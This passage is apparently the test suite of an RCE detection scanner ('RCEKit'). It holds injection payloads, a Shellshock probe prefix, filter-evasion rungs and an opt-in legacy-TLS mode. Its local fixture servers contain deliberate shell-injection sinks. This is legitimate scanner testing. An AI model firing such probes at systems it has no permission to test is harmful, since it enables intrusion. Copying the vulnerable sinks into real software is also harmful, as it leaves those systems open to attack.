        marker, so the step sent the literal string `FUZZ`, the sink saw no
        payload, and every oracle read `negative` about an exploitable
        target."""
        got = self._send({"name": "p", "method": "GET", "path": "/s?q=FUZZ"})
        self.assertEqual(got["params"].get("q"), self.PAYLOAD)

    def test_no_step_ever_sends_the_literal_marker(self):
        """The shape of the defect rather than one instance of it: a marker
        that reaches the target unsubstituted is a probe that tested
        nothing, wherever the step put it."""
        for step in (
                {"name": "p", "method": "GET", "path": "/s?q=FUZZ"},
                {"name": "p", "method": "GET", "path": "/s/FUZZ/x"},
                {"name": "p", "method": "POST", "path": "/s", "body": "q=FUZZ"},
                {"name": "p", "method": "POST", "path": "/s", "form": {"q": "FUZZ"}},
                {"name": "p", "method": "GET", "path": "/s",
                 "headers": {"X-Probe": "FUZZ"}},
        ):
            with self.subTest(step=step):
                got = self._send(step)
                self.assertNotIn("FUZZ", str(got), f"literal marker sent: {got}")

    def test_a_query_value_is_percent_encoded(self):
        """`;` and a space are reserved in a query string, so the raw payload
        would be read as structure rather than as one value."""
        with local_target(self._spy) as base:
            rcekit.ChainDelivery(
                self.gen, {"base": base, "confirm_step": "p", "steps": [
                    {"name": "p", "method": "GET", "path": "/s?q=FUZZ"}]}
            ).send("a b", 10)
        # The server decodes it back, which is the point: one value arrived.
        self.assertEqual(self.seen[-1]["params"].get("q"), "a b")

    def test_a_path_segment_keeps_its_separators(self):
        """`url_path` leaves `/` alone where `query_value` would escape it:
        a path is a path, and the step wrote the slashes it meant."""
        got = self._send({"name": "p", "method": "GET", "path": "/s/FUZZ/x"})
        self.assertTrue(got["path"].startswith("/s/"), got["path"])
        self.assertTrue(got["path"].endswith("/x"), got["path"])
        self.assertNotIn(" ", got["path"], "a raw space is not a path")

    def test_each_url_position_is_encoded_for_itself(self):
        """A step may carry the marker in both positions, and one encoder
        chosen for the whole URL would corrupt the other one."""
        got = self._send({"name": "p", "method": "GET", "path": "/s/FUZZ?q=FUZZ"})
        self.assertEqual(got["params"].get("q"), self.PAYLOAD)
        self.assertIn("/s/", got["path"])
        self.assertNotIn("FUZZ", str(got))

    # -- the marker in a JSON body -------------------------------------

    def test_a_json_step_stays_valid_json(self):
        """Raw, a payload carrying a double quote closed the string it was
        dropped into: `{"host": "FUZZ"}` became `{"host": ""; echo A B"}`.
        That is the whole `dq` sink-shape rung, on every JSON chain."""
        got = self._send({"name": "p", "method": "POST", "path": "/api",
                          "json": '{"host": "FUZZ"}'})
        document = json.loads(got["body"])          # raises on the old behaviour
        self.assertEqual(document["host"], self.PAYLOAD,
                         "the payload must survive the escaping byte for byte")

    def test_a_json_target_records_no_refusal(self):
        """The verdict the defect produced, which is worse than losing the
        rung: the target answered 400 to a body RCEKit had malformed, the
        quote-free control parsed and got through, and `payload_refused` read
        the pair as a filter. Measured at 3.19.0: 5 of 8 probes reported
        `blocked` -- "a filter refused the payload" -- against a fixture with
        no filter in it."""
        def strict_json(method, path, params, headers, body):
            try:
                document = json.loads(body)
            except ValueError:
                return (400, '{"error":"malformed JSON"}')
            return (200, "ok: " + str(document.get("host", "")))

        with local_target(strict_json) as base:
            results = self.gen.run_detection(
                [make_record(environment="unix", context="shell_double_quoted")],
                url=base + "/api", methods=["reflected"], max_payloads=8,
                timeout=15,
                delivery=rcekit.ChainDelivery(self.gen, {
                    "base": base, "confirm_step": "p", "steps": [
                        {"name": "p", "method": "POST", "path": "/api",
                         "json": '{"host": "FUZZ"}'}]}))
        self.assertTrue(results)
        self.assertEqual(self.gen.refused_probes, 0,
                         f"RCEKit blamed the target for its own body: "
                         f"{self.gen.refused_statuses}")
        self.assertNotIn("blocked", {r["verdict"] for r in results})

    # -- the marker in a header ----------------------------------------

    def test_a_header_payload_folds_its_newlines(self):
        """A header value carrying a raw newline is not a header RCEKit may
        send: http.client refuses the request, so the `newline` sink-shape
        rung was lost to `error` on every chain it went through. The
        single-request path has always folded CR/LF to spaces."""
        got = self._send({"name": "p", "method": "GET", "path": "/s",
                          "headers": {"X-Probe": "FUZZ"}},
                         payload="\necho A B")
        self.assertIsNotNone(got["probe_header"], "the request did not arrive")
        self.assertNotIn("\n", got["probe_header"])
        self.assertNotIn("\r", got["probe_header"])
        # Leading whitespace in a header value is not part of the value, so
        # the folded space itself is consumed in transit; what survives is
        # that the newline became one.
        self.assertEqual(got["probe_header"].strip(), "echo A B")

    def test_a_newline_header_probe_still_arrives(self):
        """The verdict half: the request completed, so the probe has a status
        to be judged on instead of reporting `error`."""
        with local_target(self._spy) as base:
            status, _body, _channels, _elapsed = rcekit.ChainDelivery(
                self.gen, {"base": base, "confirm_step": "p", "steps": [
                    {"name": "p", "method": "GET", "path": "/s",
                     "headers": {"X-Probe": "FUZZ"}}]}
            ).send("\necho A B", 10)
        self.assertEqual(status, 200)

    # -- the positions that were already right --------------------------

    def test_a_form_value_is_encoded_exactly_once(self):
        """`urlencode` encodes every value it is handed, so encoding the
        payload before it would percent-encode the first pass\u2019s percent
        signs. This is why `form` stays `raw`."""
        with local_target(self._spy) as base:
            rcekit.ChainDelivery(
                self.gen, {"base": base, "confirm_step": "p", "steps": [
                    {"name": "p", "method": "POST", "path": "/s",
                     "form": {"q": "FUZZ"}}]}
            ).send("a b", 10)
        self.assertEqual(self.seen[-1]["body"], "q=a+b")

    def test_a_raw_body_takes_the_payload_verbatim(self):
        """The operator chose the format, so nothing second-guesses where the
        payload lands in it."""
        got = self._send({"name": "p", "method": "POST", "path": "/s",
                          "body": "q=FUZZ"})
        self.assertEqual(got["body"], "q=" + self.PAYLOAD)

    def test_an_upload_filename_escapes_what_a_part_header_cannot_carry(self):
        """A filename is a part header. A newline there forges a new part
        rather than corrupting one value, which is an effect no notice
        afterwards can undo -- and a quote ends the filename early."""
        encoded = self.gen._encode_for_location('a"b\nc', "multipart_filename")
        self.assertNotIn("\n", encoded)
        self.assertNotIn('"', encoded.replace('\\"', ""))


class ChainQueryStringSinkTestCase(unittest.TestCase):
    """The whole path, against a sink reached through a chain\u2019s query string.

    The unit tests above pin where the payload lands. This is the one that
    would have caught the defect: the verdict an operator reads. A GET
    endpoint behind a login is the most ordinary shape a chain is pointed at,
    and it was the one shape that could not work.
    """

    def test_a_query_string_sink_behind_a_chain_reaches_executed(self):
        def sink(method, path, params, headers, body):
            pipe = sh_popen("echo " + params.get("q", "") + " 2>&1")
            return (200, "out: " + pipe.read())

        gen = RCEKit()
        with local_target(sink) as base:
            results = gen.run_detection(
                [make_record(environment="unix", context="raw")],
                url=base + "/s?q=FUZZ", methods=["reflected"], max_payloads=6,
                timeout=15,
                delivery=rcekit.ChainDelivery(gen, {
                    "base": base, "confirm_step": "p", "steps": [
                        {"name": "p", "method": "GET", "path": "/s?q=FUZZ"}]}))
        self.assertTrue(results)
        self.assertEqual(rcekit.overall_detection_verdict(results), "executed",
                         f"verdicts were {[r['verdict'] for r in results]}")


class DetectionMethodTestCase(unittest.TestCase):
    """Phase 1 — the ReflectedMath detection method and the method-driven engine.

    The confirmation invariant: a ``executed`` verdict requires a value the
    target *computed* (arithmetic on random operands), never a literal the
    payload already carried. Proven end-to-end against a live ``/vuln`` sink
    that executes vs a ``/reflect`` sink that only echoes — the direct
    false-positive-resistance gate from the design brief.
    """

    def setUp(self):
        self.gen = RCEKit()
        self.method = ReflectedMath(self.gen)

    def test_build_probes_carry_a_computed_expected_value(self):
        import random as _random
        rec = make_record(environment="unix", context="raw")
        probes = self.method.build_probes(rec, _random.Random(1))
        self.assertTrue(probes)
        for probe in probes:
            # The expected value is a sum the payload never spells out literally,
            # so only execution can put it in the response.
            self.assertNotIn(probe.expected, probe.payload)
            # `forbidden` is the un-executed literal, which IS in the payload;
            # its survival in a response means reflection, not execution.
            self.assertIsNotNone(probe.forbidden)
            self.assertIn(probe.forbidden, probe.payload)

    def test_windows_probe_uses_cmd_arithmetic(self):
        import random as _random
        rec = make_record(environment="windows", context="raw")
        probes = self.method.build_probes(rec, _random.Random(1))
        self.assertTrue(probes)
        self.assertIn("set /a", probes[0].payload)

    def test_confirm_distinguishes_execution_reflection_and_control(self):
        import random as _random
        rec = make_record(environment="unix", context="raw")
        probe = self.method.build_probes(rec, _random.Random(7))[0]
        # Execution: the computed value is present, the literal is gone.
        exec_body = f"output: {probe.expected} done"
        self.assertEqual(
            self.method.confirm(Observation(200, exec_body, control_body="idle"), probe).status,
            "executed")
        # Reflection: the target echoes the payload; the sum is never produced.
        self.assertEqual(
            self.method.confirm(Observation(200, probe.payload, control_body="idle"), probe).status,
            "negative")
        # Value also present without the payload -> not attributable to execution.
        self.assertEqual(
            self.method.confirm(Observation(200, exec_body, control_body=exec_body), probe).status,
            "inconclusive")

    def test_confirm_holds_when_target_also_echoes_the_payload(self):
        import random as _random
        rec = make_record(environment="unix", context="raw")
        probe = self.method.build_probes(rec, _random.Random(9))[0]
        # The computed value AND the raw expression are both present — the classic
        # command-injection sink that echoes the input (e.g. "PING <input>") while
        # also executing it. The computed value is unforgeable proof of execution,
        # so this must stay `executed`; the reflection is only noted.
        body = f"{probe.expected} but also {probe.forbidden}"
        verdict = self.method.confirm(Observation(200, body, control_body="idle"), probe)
        self.assertEqual(verdict.status, "executed")
        self.assertIn("reflects the payload verbatim", verdict.evidence)

    def test_sink_raw_omits_leading_separator(self):
        # A sink that runs the injected input as the *whole* command (e.g. a
        # qx/$input/ backdoor) has no surrounding command to break out of, so a
        # leading `;` would be a shell syntax error. `--sink-raw` must send the
        # shell probes as bare commands while keeping the computed-value invariant.
        import random as _random
        rec = make_record(environment="unix", context="raw")
        default_probe = ReflectedMath(self.gen).build_probes(rec, _random.Random(3))[0]
        self.assertTrue(default_probe.payload.startswith("; "))
        raw = ReflectedMath(self.gen, {"sink_raw": True}).build_probes(rec, _random.Random(3))
        for probe in raw:
            self.assertFalse(probe.payload.lstrip().startswith(";"))
            # The expected sum is still absent from the payload, so only execution
            # can place it in the response — the invariant is untouched.
            self.assertNotIn(probe.expected, probe.payload)
        self.assertTrue(raw[0].payload.startswith("echo "))
        # The other shell-based methods drop the separator too.
        timing = ParametricTime(self.gen, {"sink_raw": True, "time_base": 2}).build_probes(
            rec, _random.Random(3))
        self.assertTrue(any(p.payload.startswith("sleep ") for p in timing))
        self.assertFalse(any(p.payload.lstrip().startswith(";") for p in timing))
        file_cfg = {"sink_raw": True, "webroot": "/var/www", "web_base_url": "http://t"}
        file_probe = FileBased(self.gen, file_cfg).build_probes(rec, _random.Random(3))[0]
        self.assertTrue(file_probe.payload.startswith("echo "))
        self.assertFalse(file_probe.payload.lstrip().startswith(";"))

    def test_delivery_error_is_error_not_negative(self):
        # status=None means the request never reached the target (delivery/TLS
        # failure). Reporting that as `negative` would read as "not vulnerable",
        # so every method must return `error` instead.
        import random as _random
        rec = make_record(environment="unix", context="raw")
        probe = self.method.build_probes(rec, _random.Random(5))[0]
        self.assertEqual(
            self.method.confirm(Observation(None, "<urlopen error ...>"), probe).status,
            "error")
        fb = FileBased(self.gen, {"webroot": "/var/www", "web_base_url": "http://t"})
        fprobe = fb.build_probes(rec, _random.Random(5))[0]
        self.assertEqual(
            fb.confirm(Observation(None, "err", followup_body=None), fprobe).status, "error")
        pt = ParametricTime(self.gen, {"time_base": 1})
        series = [(p, Observation(None, "err", elapsed=0.0))
                  for p in pt.build_probes(rec, _random.Random(5))]
        self.assertEqual(pt.confirm_series(series).status, "error")

    def test_insecure_is_opt_in(self):
        # Default keeps certificate verification (context None = urllib default);
        # --insecure disables it, like curl -k, only when the operator opts in.
        import ssl
        self.assertIsNone(self.gen._verify_ssl_context())
        self.gen.insecure = True
        ctx = self.gen._verify_ssl_context()
        self.assertEqual(ctx.verify_mode, ssl.CERT_NONE)
        self.assertFalse(ctx.check_hostname)

    def test_insecure_reaches_back_to_a_legacy_tls_stack(self):
        """Not verifying a certificate is not the same as completing a handshake.

        OpenSSL 3.x refuses the key sizes and signature algorithms that software
        of the era this tool gets pointed at still offers, so a context that only
        turned verification off never reaches the target: Webmin 1.910 — the
        build the README's `reflected` row rests on — answers
        `SSLV3_ALERT_HANDSHAKE_FAILURE`, every probe comes back `error`, and the
        sink behind that handshake is never tested at all.

        Asserted on the context rather than against a live legacy server: the
        certificate such a server needs cannot be generated with the standard
        library, and this project takes no dependency to find out."""
        import ssl
        self.gen.insecure = True
        ctx = self.gen._verify_ssl_context()
        strict = ssl.create_default_context()
        # It must reach further back on both axes an old server fails: the
        # protocol floor and the accepted cipher set.
        #
        # The floor is asserted against TLS 1.0 directly rather than compared
        # with the default's. On Python 3.8 and 3.9 that default is the sentinel
        # MINIMUM_SUPPORTED (-2), which marks "whatever this build allows"
        # instead of naming a point on the ordering -- so `ours <= theirs` asks
        # the enum a question it cannot answer, and fails on exactly the two
        # interpreters where the default is already the most permissive value
        # there is.
        self.assertIn(ctx.minimum_version,
                      (ssl.TLSVersion.MINIMUM_SUPPORTED, ssl.TLSVersion.TLSv1),
                      "the permissive context must admit TLS 1.0 or lower")
        lenient = {c["name"] for c in ctx.get_ciphers()}
        modern = {c["name"] for c in strict.get_ciphers()}
        self.assertTrue(modern <= lenient,
                        "the permissive context must keep everything a modern default accepts")
        self.assertTrue(lenient - modern,
                        "the permissive context must accept ciphers a modern default refuses")

    def test_a_run_that_did_not_ask_stays_strict(self):
        # The one thing this must not do: weaken a run that never opted in.
        # Without --insecure the context is still None, which is urllib's own
        # certificate-verifying default.
        fresh = RCEKit()
        self.assertIsNone(fresh._verify_ssl_context())
        self.assertFalse(getattr(fresh, "insecure", False))

    def test_reflected_math_confirms_on_executing_target_only(self):
        # /vuln runs the injected string through a shell (real execution);
        # /reflect echoes it verbatim without executing. ReflectedMath must
        # confirm on the former and never on the latter.
        import http.server
        import os
        import socketserver
        import threading
        import urllib.parse as up

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                parsed = up.urlparse(self.path)
                cmd = up.parse_qs(parsed.query).get("cmd", [""])[0]
                self.send_response(200)
                self.end_headers()
                if parsed.path == "/vuln":
                    pipe = sh_popen("echo " + cmd + " 2>&1")  # command-injection sink
                    out = pipe.read()
                    pipe.close()
                else:  # /reflect: echo input, never execute
                    out = cmd
                try:
                    self.wfile.write(out.encode(errors="replace"))
                except BrokenPipeError:
                    pass

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            rec = make_record(environment="unix", context="raw")
            vuln = self.gen.run_detection(
                [rec], url=f"http://127.0.0.1:{port}/vuln?cmd=FUZZ", methods=["reflected"])
            confirmed = [r for r in vuln if r["verdict"] == "executed"]
            self.assertTrue(confirmed, "ReflectedMath must confirm against an executing sink")
            self.assertTrue(all(r["tier"] == "executed" and r["method"] == "reflected"
                                for r in confirmed))

            reflect = self.gen.run_detection(
                [rec], url=f"http://127.0.0.1:{port}/reflect?cmd=FUZZ", methods=["reflected"])
            self.assertFalse([r for r in reflect if r["verdict"] == "executed"],
                             "a target that only echoes input must never be confirmed")
        finally:
            server.shutdown()
            server.server_close()

    def test_argv_confirms_on_an_option_parsing_sink_only(self):
        # The /vuln vs /reflect gate for `argv`, and it has a third route the
        # other methods do not need.
        #
        # /vuln models the GitList shape faithfully: the value arrives as ONE
        # argv element of a program spawned with no shell, so no separator in
        # it can do anything, and only an option the program itself honours
        # runs a command. /reflect names the value back instead. /shell is the
        # near neighbour that keeps the two methods apart -- an ordinary
        # command-injection sink, where `reflected` works and `argv` should
        # not be what finds it.
        import http.server
        import shlex
        import socketserver
        import threading
        import urllib.parse as up

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                parsed = up.urlparse(self.path)
                value = up.parse_qs(parsed.query).get("q", [""])[0]
                self.send_response(200)
                self.end_headers()
                if parsed.path == "/vuln":
                    # One argv element, exactly as escapeshellarg produces.
                    # Nothing here splits it and nothing passes it to a shell.
                    argv = ["grep", "-i", "--line-number", value, "master"]
                    out = ""
                    for arg in argv:
                        if arg.startswith("--open-files-in-pager="):
                            # git runs the pager through a shell and appends
                            # the path it would have paged.
                            pager = arg.split("=", 1)[1]
                            pipe = sh_popen(pager + " /dev/null 2>&1")
                            out = pipe.read()
                            pipe.close()
                elif parsed.path == "/shell":
                    pipe = sh_popen("echo " + value + " 2>&1")
                    out = pipe.read()
                    pipe.close()
                else:  # /reflect: name the value back, never run anything
                    out = "no match for " + shlex.quote(value)
                try:
                    self.wfile.write(out.encode(errors="replace"))
                except BrokenPipeError:
                    pass

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        base = f"http://127.0.0.1:{port}"
        config = {"argv_binaries": ("git",)}
        try:
            rec = make_record(environment="unix", context="raw")

            vuln = self.gen.run_detection([rec], url=f"{base}/vuln?q=FUZZ",
                                          methods=["argv"], config=config)
            confirmed = [r for r in vuln if r["verdict"] == "executed"]
            self.assertTrue(confirmed, "argv must confirm against an option-parsing sink")
            self.assertTrue(all(r["tier"] == "executed" and r["method"] == "argv"
                                for r in confirmed))

            reflect = self.gen.run_detection([rec], url=f"{base}/reflect?q=FUZZ",
                                             methods=["argv"], config=config)
            self.assertFalse([r for r in reflect if r["verdict"] == "executed"],
                             "a target that only names the value back must never be confirmed")
        finally:
            server.shutdown()
            server.server_close()

    def test_reflected_cannot_reach_an_argv_sink_which_is_why_argv_exists(self):
        # The property the whole method rests on, and the unit form of its
        # bench control. The application is doing the correct thing -- the
        # value is one argv element -- so every separator `reflected` builds
        # is inert, and a method that reported otherwise would be naming the
        # wrong class.
        import http.server
        import socketserver
        import threading
        import urllib.parse as up

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                value = up.parse_qs(up.urlparse(self.path).query).get("q", [""])[0]
                argv = ["grep", "-i", "--line-number", value, "master"]
                out = ""
                for arg in argv:
                    if arg.startswith("--open-files-in-pager="):
                        pipe = sh_popen(arg.split("=", 1)[1] + " /dev/null 2>&1")
                        out = pipe.read()
                        pipe.close()
                self.send_response(200)
                self.end_headers()
                try:
                    self.wfile.write(out.encode(errors="replace"))
                except BrokenPipeError:
                    pass

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            rec = make_record(environment="unix", context="raw")
            results = self.gen.run_detection(
                [rec], url=f"http://127.0.0.1:{port}/?q=FUZZ", methods=["reflected"])
            self.assertFalse(
                [r for r in results if r["verdict"] == "executed"],
                "reflected must not confirm where escapeshellarg did its job; if this "
                "starts passing, argv's negative control has stopped measuring anything")
            self.assertTrue(results, "the probes must still have reached the target")
        finally:
            server.shutdown()
            server.server_close()

    def test_confirms_echo_back_command_injection(self):
        # Regression for the most common real-world sink: a tool that echoes the
        # input back (e.g. "PING <input> ...") AND executes it. The reflected
        # literal `$((a+b))` must NOT downgrade the genuine RCE — the tag-wrapped
        # computed value is still unforgeable proof of execution.
        import http.server
        import os
        import socketserver
        import threading
        import urllib.parse as up

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                ip = up.parse_qs(up.urlparse(self.path).query).get("ip", [""])[0]
                out = sh_popen("ping -c 1 " + ip + " 2>&1").read()  # injection sink
                self.send_response(200)
                self.end_headers()
                # Echoes the raw input verbatim next to the executed output.
                self.wfile.write(f"PING {ip}\n{out}".encode(errors="replace"))

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            rec = make_record(environment="unix", context="raw")
            results = self.gen.run_detection(
                [rec], url=f"http://127.0.0.1:{port}/ping?ip=FUZZ", methods=["reflected"])
            confirmed = [r for r in results if r["verdict"] == "executed"]
            self.assertTrue(confirmed, "echo-back command injection must be confirmed, not downgraded")
        finally:
            server.shutdown()
            server.server_close()

    def test_methods_flag_rejects_unknown_method(self):
        # The CLI validates --methods before firing anything at the target.
        result = subprocess.run(
            [sys.executable, str(SCRIPT), "--verify-url", "http://127.0.0.1:9/x?q=FUZZ",
             "--methods", "bogus", "--acknowledge-consent"],
            cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=120)
        self.assertIn("Unknown --methods", result.stdout)


class ShellshockProbeTestCase(unittest.TestCase):
    """The Shellshock shape inside `reflected` (CVE-2014-6271).

    Every other shape in that method breaks *out* of a command the application
    is assembling. This one is never part of a command: a CGI server copies the
    header into the environment and a vulnerable bash runs the text after the
    function definition while it starts up. So the value has to *begin* with
    `() {` -- which is what these tests pin, because a separator or a quote in
    front of it turns the one shape that reaches this sink into a wasted
    request."""

    PREFIX = "() { :;}; "

    def setUp(self):
        self.gen = RCEKit()

    def _shapes(self, context="raw", environment="unix", config=None):
        import random as _random
        meth = ReflectedMath(self.gen, config)
        rec = make_record(environment=environment, context=context)
        return [p for p in meth.build_probes(rec, _random.Random(5))
                if p.carrier == "shellshock"]

    def test_the_shape_begins_with_the_function_definition(self):
        probes = self._shapes()
        self.assertEqual(len(probes), 1, "one request per carrier, not one per separator")
        probe = probes[0]
        self.assertTrue(probe.payload.startswith(self.PREFIX), probe.payload)
        self.assertIsNone(probe.separator)
        # The two blank lines close the CGI header block; without them the
        # server reads the computed value as a malformed header and discards it.
        self.assertIn("; echo; echo; echo ", probe.payload)
        # The confirmation invariant, unchanged: the sum is absent from the
        # payload and the un-executed literal is present.
        self.assertNotIn(probe.expected, probe.payload)
        self.assertIn(probe.forbidden, probe.payload)

    def test_no_separator_is_prepended(self):
        # `_wrap_variants` builds one body per candidate separator and every
        # other shape here goes through it. This one must not: `; () { :;}` is
        # no longer a function definition and reaches nothing. Asserted against
        # the dialect's whole separator table rather than against `;` alone,
        # and against the bare core, so a prefix of any kind fails it.
        payload = self._shapes()[0].payload
        for separator in ReflectedMath.DEFAULT_SEPARATORS["unix"]:
            self.assertFalse(payload.startswith(separator.strip() or separator),
                             (separator, payload))
        self.assertEqual(payload.index("() { :;};"), 0, payload)

    def test_it_is_sent_at_quick_depth_as_well_as_full(self):
        # One request, and the only shape that reaches a Shellshock sink --
        # which is not the saving `--probe-depth quick` exists for.
        for depth in ("quick", "full"):
            self.assertEqual(len(self._shapes(config={"probe_depth": depth})), 1, depth)

    def test_only_a_context_that_prepends_nothing_carries_it(self):
        # Carried: the contexts that hand the value to the sink as its own
        # first bytes. `xml` and `json` escape the body but prepend nothing,
        # and the parser in between undoes the escaping.
        for context in ("raw", "html", "unix_shell", "json", "xml"):
            self.assertEqual(len(self._shapes(context=context)), 1, context)
        # Refused, and the first two are the near neighbours: `attribute`
        # opens with a quote and `attribute_unquoted` with a single space --
        # one character, invisible in a diff, and enough that bash no longer
        # reads a function definition.
        for context in ("attribute", "attribute_unquoted", "shell_single_quoted",
                        "shell_double_quoted", "shell_subshell", "shell_backtick",
                        "xml_cdata", "javascript", "sql", "php", "yaml"):
            self.assertEqual(self._shapes(context=context), [], context)

    def test_the_cmd_and_powershell_dialects_do_not_get_it(self):
        # bash parses the environment; cmd.exe and PowerShell do not, so the
        # shape would be a request that cannot confirm.
        for environment, context in (("windows", "windows_cmd"),
                                     ("windows", "powershell")):
            self.assertEqual(self._shapes(context=context, environment=environment),
                             [], context)

    def test_a_declared_filter_drops_it_through_the_same_gate(self):
        # `--deny-chars` describes a filter the tester already measured. The
        # shape carries braces and parentheses by construction, so a target
        # that strips them cannot be reached and the request is not sent.
        import random as _random
        meth = ReflectedMath(self.gen, {"deny_chars": "{"})
        rec = make_record(environment="unix", context="raw")
        kept, reasons = meth.filter_probes(meth.build_probes(rec, _random.Random(5)))
        self.assertEqual([p for p in kept if p.carrier == "shellshock"], [])
        self.assertTrue(any("'{'" in reason for reason in reasons), reasons)

    def test_a_declared_sink_shape_suppresses_it(self):
        # The ladder's contract, and the first version of this shape broke all
        # four of its tests: `--sink-raw`, `--sink-shape` and `--separators`
        # each say the value lands inside a command the application built, so
        # a shape that is never in a command could only come back negative.
        # Same reasoning that drops the `raw` rung when separators are named.
        for config in ({"sink_raw": True},
                       {"sink_shapes": ("sep", "chain")},
                       {"sink_shapes": ("raw",)},
                       {"separators": ["| "]}):
            self.assertEqual(self._shapes(config=config), [], config)

    def test_an_explicit_context_does_not_suppress_it(self):
        # The near neighbour, and the one that would make the gate useless:
        # `--contexts raw` says where in the *serialization* the value sits,
        # not that it lands inside a command. An operator who suspects a CGI
        # narrows exactly this way, so reading it here would silence the shape
        # for the run most likely to want it.
        for config in ({"contexts_explicit": True},
                       {"probe_depth": "quick", "contexts_explicit": True},
                       {"evade": "none"},
                       {"sink_env": "unix"}):
            self.assertEqual(len(self._shapes(config=config)), 1, config)

    def test_the_gate_is_the_printed_plan(self):
        # One source of truth, and the reason the shape became a rung: the
        # engine's answer and the pre-flight plan's are now the same read, so
        # a shape being held back is something the operator can see rather
        # than infer from the traffic.
        for config in ({}, {"sink_raw": True}, {"sink_shapes": ("sep",)},
                       {"sink_shapes": ("env",)}, {"separators": ["| "]},
                       {"contexts_explicit": True}, {"sink_env": "unix"},
                       {"sink_env": "windows"}, {"sink_env": "powershell"}):
            rungs = rcekit.effective_sink_shapes(config)
            self.assertEqual(ReflectedMath(self.gen, config)._env_rung_selected(),
                             "env" in rungs, config)
            named = any(" env " in line for line in rcekit.sink_shape_plan(rungs))
            self.assertEqual(named, "env" in rungs, config)

    def test_asking_for_the_rung_alone_sends_this_shape_and_nothing_else(self):
        # `--sink-shape env` is the narrowing this rung exists to make
        # possible: one request per carrier instead of 37, for an operator who
        # already knows the endpoint is a CGI. The separator sweep goes empty
        # on purpose -- the only shape left supplies its own way into the
        # shell, which is what `_separators` documents for `--sink-shape sq`.
        import random as _random
        probes = ReflectedMath(self.gen, {"sink_shapes": ("env",)}).build_probes(
            make_record(environment="unix", context="raw"), _random.Random(3))
        self.assertEqual([p.carrier for p in probes], ["shellshock"])
        self.assertTrue(probes[0].payload.startswith("() {"))
        # The near neighbour: the default ladder still sends the whole sweep,
        # so this is a narrowing rather than a shape the rung smuggled in.
        full = ReflectedMath(self.gen).build_probes(
            make_record(environment="unix", context="raw"), _random.Random(3))
        self.assertGreater(len(full), 1)
        self.assertEqual(len([p for p in full if p.carrier == "shellshock"]), 1)

    def test_a_dialect_that_does_not_parse_its_environment_has_no_rung(self):
        # cmd.exe and PowerShell never read a function definition out of
        # their environment, so naming the rung for them would describe a
        # request that is not sent -- and the plan is presented as an audit of
        # the traffic about to go out. This is the only place that term is
        # measured: a pinned non-unix `--sink-env` already routes every carrier
        # to the dialect's own branch of `build_probes`, which never reaches
        # `_shellshock_probes`, so a probe-count test would pass with the term
        # removed.
        import random as _random
        for sink_env in ("windows", "powershell"):
            self.assertNotIn("env", rcekit.effective_sink_shapes(
                {"sink_env": sink_env}), sink_env)
        self.assertIn("env", rcekit.effective_sink_shapes({"sink_env": "unix"}))
        self.assertEqual(rcekit.SINK_SHAPE_ENV_DIALECTS, frozenset({"unix"}))
        probes = ReflectedMath(self.gen, {"sink_shapes": ("env",)}).build_probes(
            make_record(environment="windows", context="windows_cmd"),
            _random.Random(3))
        self.assertEqual(probes, [])

    def test_the_rung_is_spelled_the_same_everywhere_the_cli_reads_it(self):
        # A rung the parser refuses is a flag the operator cannot use, and the
        # help text is built from the same tuple -- so a typo in one place is
        # caught here rather than by someone narrowing a run to nothing.
        self.assertIn("env", rcekit.SINK_SHAPE_RUNGS)
        self.assertEqual(rcekit.parse_sink_shapes("env"), ("env",))
        self.assertEqual(rcekit.parse_sink_shapes("env,sep"), ("env", "sep"))
        with self.assertRaises(ValueError) as ctx:
            rcekit.parse_sink_shapes("envv")
        self.assertIn("envv", str(ctx.exception))

    def test_it_declares_itself_unevadable_and_the_others_do_not(self):
        # `${IFS}` is a space to the shell wherever a word boundary is all that
        # is wanted. bash matched the *literal* `() {`, so a rung applied here
        # does not evade a filter, it sends a different payload -- and the near
        # neighbour is the point: every other shape this method builds stays
        # evadable, so the declaration is about this one and not a blanket off.
        import random as _random
        probes = ReflectedMath(self.gen).build_probes(
            make_record(environment="unix", context="raw"), _random.Random(5))
        shape = next(p for p in probes if p.carrier == "shellshock")
        self.assertFalse(shape.evadable)
        others = [p for p in probes if p.carrier != "shellshock"]
        self.assertTrue(others)
        self.assertTrue(all(p.evadable for p in others),
                        [p.payload for p in others if not p.evadable])

    def _signature_filter_route(self, method, path, params, headers, body):
        """A CGI behind a filter that refuses the Shellshock signature.

        403 for a header value beginning `() {`, and 200 for anything else --
        including a rewritten retry, which is the whole problem: a real bash
        imports a function only from a value beginning with those four
        characters, so the retry reaches nothing and the filter that refused
        the real probe answers 200 to it."""
        if headers.get("User-Agent", "").startswith("() {"):
            return 403, "forbidden by policy"
        return 200, "<html>status ok</html>"

    def _filtered_run(self, evade):
        rec = make_record(environment="unix", context="raw")
        with local_target(self._signature_filter_route) as base:
            rows = self.gen.run_detection(
                [rec], url=base + "/cgi-bin/status", methods=["reflected"],
                headers=["User-Agent: FUZZ"], timeout=10,
                config={"probe_depth": "quick", "evade": evade})
        return [r for r in rows if "{" in r.get("payload", "")
                and ":;}" in r.get("payload", "")]

    def test_a_refused_shape_reports_blocked_at_every_evade_ceiling(self):
        # The regression, measured before the fix: with `--evade high` -- the
        # CLI default -- the retry went out as `()${IFS}{${IFS}:;};...`, the
        # filter let it through, and the row read `(200, 'negative')` about a
        # sink the canonical probe had just proven was guarded. `--evade none`
        # read `(403, 'blocked')`. The ceiling must not change the verdict.
        for evade in ("none", "low", "high"):
            rows = self._filtered_run(evade)
            self.assertEqual(len(rows), 1, (evade, rows))
            self.assertEqual((rows[0]["status"], rows[0]["verdict"]),
                             (403, "blocked"), evade)
